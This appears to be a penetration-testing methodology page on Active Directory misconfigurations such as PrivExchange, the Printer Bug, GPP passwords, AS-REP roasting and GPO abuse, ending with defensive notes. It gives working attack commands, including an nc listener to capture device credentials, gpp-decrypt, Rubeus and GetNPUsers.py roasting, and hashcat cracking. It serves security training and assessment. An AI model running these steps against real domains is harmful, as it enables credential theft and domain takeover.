---
layout: book
title: "Other Misconfigurations"
subtitle: "Exchange groups, PrivExchange, Printer Bug, passwords in descriptions and SYSVOL, GPP passwords, AS-REP roasting and GPO abuse"
permalink: /methodology/ad-enumeration/misconfigurations/
---

Many of the most useful findings in AD are not exploits. They are settings that someone changed for convenience, or software that added rights during installation. This page covers the ones you will see most often.

## Exchange-related group membership

The `Exchange Windows Permissions` group is not a protected group, but its members can write a DACL to the domain object. That is enough to grant DCSync rights to any account in the group, which can be done through an ACL misconfiguration or through a compromised account in the Account Operators group.

`Organization Management` is also powerful. It can read the mailboxes of all domain users, and it has full control of the `Microsoft Exchange Security Groups` OU, which contains `Exchange Windows Permissions`.

Check the membership of these groups and their ACLs in BloodHound. Exchange adds many ACL changes when it is installed, so check the domain object ACL after any Exchange deployment.

## PrivExchange

PrivExchange is a flaw in the Exchange `PushSubscription` feature. Any domain user with a mailbox can make the Exchange server authenticate to a host of their choice over HTTP. The Exchange service runs as SYSTEM, so the resulting authentication can be relayed to LDAP. A relayed Exchange account with the right to write the domain's ACL can then grant itself DCSync, dump the NTDS database, or relay to other hosts in the domain.

## Printer Bug

The Printer Bug is a flaw in the MS-RPRN (Print System Remote Protocol) interface. Any domain user can connect to the spooler named pipe, call `RpcOpenPrinter`, then call `RpcRemoteFindFirstPrinterChangeNotificationEx`, and make the server authenticate to a host of their choice over SMB.

The forced authentication can be relayed to LDAP to grant DCSync, or to grant resource-based constrained delegation to a computer account you control. In a trusted forest, the same flaw can help you reach a DC in the partner domain, if you have admin on the first DC and the trust allows TGT delegation.

Check whether the spooler is running on a DC:

```powershell
Import-Module .\SecurityAssessment.ps1
Get-SpoolStatus -ComputerName DC01.CORP.LOCAL
```

`True` means the spooler service is running, so the bug can be triggered.

## MS14-068

MS14-068 was a Kerberos flaw. A Kerberos ticket contains the user's group membership in the Privilege Attribute Certificate (PAC). The KDC signs the PAC so it cannot be altered. The flaw allowed a forged PAC to be accepted as valid, so an attacker could present an account as a member of Domain Admins. Tools such as `pykek` implemented it.

This is an old vulnerability, fixed in 2014. Check the patch level of your DCs before you spend time on it, and treat a DC that still allows it as a serious finding.

## Sniffing LDAP credentials

Many applications and printers store LDAP credentials in their web admin console so they can query AD. Sometimes those credentials can be read in cleartext. Many devices also have a "test connection" function. If you can change the LDAP server address to your attack host, the device sends its bind credentials to you. Run a listener on port 389 with netcat, then trigger the test:

```bash
nc -lvnp 389
```

The bind request may show the credentials in cleartext, if the device uses simple bind over an unencrypted connection.

## Enumerating DNS records

DNS records show the naming scheme for hosts, which helps you read BloodHound and scan output. `adidnsdump` pulls every record in the AD-integrated DNS zones:

```bash
adidnsdump -u CORP\\USER_A ldap://DC_IP
```

Add `-r` to resolve records that the zone does not return directly with an A query:

```bash
adidnsdump -u CORP\\USER_A ldap://DC_IP -r
```

The output is a CSV file (`records.csv`) with a `type,name,value` format:

```text
type,name,value
A,CHILD,CHILD_DC_IP
A,ForestDnsZones,DC_IP
AAAA,DomainDnsZones,...
```

## Passwords in description fields

Passwords are sometimes stored in the description or notes field of a user object. Check the descriptions for every account:

```powershell
Get-DomainUser * | Select-Object samaccountname,description | Where-Object {$_.Description -ne $null}
```

In one lab, a service account's description held its password, with a note that said not to change it. Treat every description as a possible secret.

## PASSWD_NOTREQD

The `PASSWD_NOTREQD` flag means the account is exempt from the domain's minimum length rules. It may have a short password, or none at all. Find the accounts with the flag:

```powershell
Get-DomainUser -UACFilter PASSWD_NOTREQD | Select-Object samaccountname,useraccountcontrol
```

## Credentials in SMB shares and SYSVOL scripts

SYSVOL is readable by every authenticated domain user. It holds logon scripts, and scripts often contain hard-coded credentials, connection strings and service account passwords. Check it on every engagement:

```powershell
ls \\dc01\SYSVOL\CORP.LOCAL\scripts
```

Search for common keywords across the share with Snaffler or with `Select-String`:

```powershell
Get-ChildItem -Recurse \\dc01\SYSVOL\CORP.LOCAL | Select-String -Pattern "password","pwd","cred"
```

## Group Policy Preferences (GPP) passwords

When an administrator creates a GPP that sets a local account password, the password is written to an XML file in SYSVOL. The file is also cached on every endpoint the policy applies to. The password is stored in the `cpassword` attribute, encrypted with AES-256. Microsoft published the key in 2012 and removed the ability to set the password through GPP in 2014, but old files often remain.

Any domain user can read the XML files, because SYSVOL is readable by all authenticated users. Decrypt the value with `gpp-decrypt`:

```bash
gpp-decrypt CPASSWORD
```

The output is the cleartext password.

NetExec can search for GPP passwords and auto-logon credentials across the domain:

```bash
sudo nxc smb DC_IP -u USER_A -p PASS -M gpp_autologin
```

Auto-logon settings in Group Policy can also store a cleartext password in the registry on each endpoint, which is the same kind of finding.

## AS-REP roasting

If an account has Kerberos pre-authentication disabled (`DONT_REQ_PREAUTH`, value `4194304`), anyone can request a TGT for it without a password. The response (AS-REP) is encrypted with the account's password, so you can crack it offline. No SPN is needed, unlike Kerberoasting.

Pre-authentication is the step where the user proves they know the password, by encrypting a timestamp. If it is disabled, the DC issues the encrypted TGT to anyone who asks.

An attacker with `GenericWrite` or `GenericAll` over an account can also turn this setting on for that account and then roast it. That is a change to the object, so record it.

Find accounts with pre-authentication disabled:

```powershell
Get-DomainUser -PreauthNotRequired | select samaccountname,userprincipalname,useraccountcontrol | fl
```

Get the AS-REP for one account, in hashcat format, with Rubeus:

```powershell
.\Rubeus.exe asreproast /user:ASREP_USER /nowrap /format:hashcat
```

Kerbrute returns the AS-REP automatically for any user that does not require pre-authentication, during username enumeration.

From Linux, Impacket's `GetNPUsers.py` checks a list of usernames without a password:

```bash
GetNPUsers.py CORP.LOCAL/ -dc-ip DC_IP -no-pass -usersfile valid_ad_users
```

It prints the hashes in hashcat format. Crack with mode `18200`:

```bash
hashcat -m 18200 asrep_hashes.txt /path/to/wordlist.txt
```

## Group Policy Object (GPO) abuse

A GPO is a set of settings applied to users or computers in an OU. If you gain write rights over a GPO, you can change its settings to run code on every machine it applies to. That is a lateral-movement, privilege-escalation and persistence path.

Typical abuses:

- Add a right to a user, such as `SeDebugPrivilege`, `SeTakeOwnershipPrivilege` or `SeImpersonatePrivilege`.
- Add a local admin user to one or more hosts.
- Create an immediate scheduled task that runs a command.

Enumerate GPO names and their links:

```powershell
Get-DomainGPO | select displayname
Get-GPO -All | Select DisplayName
```

Find GPOs where `Domain Users` has write rights:

```powershell
$sid = Convert-NameToSid "Domain Users"
Get-DomainGPO | Get-ObjectAcl | ?{$_.SecurityIdentifier -eq $sid}
```

In the lab, `Domain Users` had `WriteProperty` and `WriteDacl` on a GPO applied to one OU containing four computers. Those rights let any domain user give themselves full control of the GPO.

Convert a GPO GUID to its display name:

```powershell
Get-GPO -Guid GPO_GUID
```

GPO tools that report these issues include PowerView, BloodHound, `group3r`, `ADRecon` and PingCastle. For exploitation, SharpGPOAbuse can add a user to a local group on the affected computers, or create a scheduled task that gives you a shell.

## Defensive notes

- Audit the Exchange groups and their ACLs. Remove rights added by installation that you do not need.
- Patch and restrict the Print Spooler on DCs (disable it where it is not needed).
- Disable LDAP and SMB services that accept simple bind over an unencrypted connection, and require LDAP signing.
- Never store passwords in descriptions, scripts or SYSVOL. Search existing SYSVOL files for them and rotate any credential found.
- Remove any GPP XML that contains `cpassword`, and delete the cached copies.
- Clear `DONT_REQ_PREAUTH` from accounts unless the application requires it. Use long, random passwords for accounts that do need it.
- Restrict who can edit GPOs, and audit changes to GPO objects.
